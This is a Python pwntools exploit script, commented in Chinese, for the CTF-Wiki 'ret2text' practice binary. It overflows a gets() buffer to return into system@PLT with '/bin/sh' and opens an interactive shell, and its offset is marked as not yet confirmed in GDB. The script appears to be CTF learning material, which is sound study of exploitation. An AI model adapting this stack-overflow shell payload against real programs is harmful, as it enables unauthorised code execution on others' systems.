#!/usr/bin/env python3
"""
ret2text — 基础控制流劫持（方法 2：调用 PLT）
================================================
程序：CTF-Wiki 提供的 ret2text（32 位 i386 ELF）

漏洞：main() 中使用 gets()，不限制输入长度，导致栈溢出。
利用：overflow 覆盖返回地址 → 调用 system@PLT，传入 .rodata 中的 "/bin/sh" 字符串

实际分析结果（macOS ELF 解析）：
  - system@PLT   = 0x8048490
  - "/bin/sh"    = 0x8048763 (.rodata)
  - main 地址    = 0x8048648

调用约定（32 位 i386 cdecl）：
  栈结构：[填充数据] [saved_ebp] [返回地址] [参数1] [参数2] ...
  system(arg) → stack: [system_addr][fake_ret][arg]
"""

from pwn import *

BINARY = './binaries/ret2text'

def exploit(debug=False):
    # 实际地址（通过 Python ELF 解析工具分析得到）
    system_plt = 0x8048490
    bin_sh_str = 0x8048763

    # 偏移量（待 GDB 确认）
    # 假设：buf 距离 EBP 0x64，saved_ebp 4 字节 → offset = 0x64 + 4 = 0x68
    offset = 0x68  # 需在容器内 GDB 调试确认

    payload = flat(
        b'A' * offset,       # 填充到返回地址
        system_plt,          # 返回地址：system@PLT
        0xdeadbeef,          # fake return addr (system 返回后的地址，无关紧要)
        bin_sh_str           # system 的第一个参数："/bin/sh"
    )

    log.info(f"system@PLT:  {hex(system_plt)}")
    log.info(f"/bin/sh str: {hex(bin_sh_str)}")
    log.info(f"payload len: {len(payload)} bytes")

    if debug:
        p = gdb.debug(BINARY, '''
            b main
            b *0x080486ae
            continue
        ''')
    else:
        p = process(BINARY)

    # 等待提示
    p.recvuntil(b'know anything')
    p.sendline(payload)
    p.interactive()

if __name__ == '__main__':
    import sys
    exploit(debug=('--debug' in sys.argv))
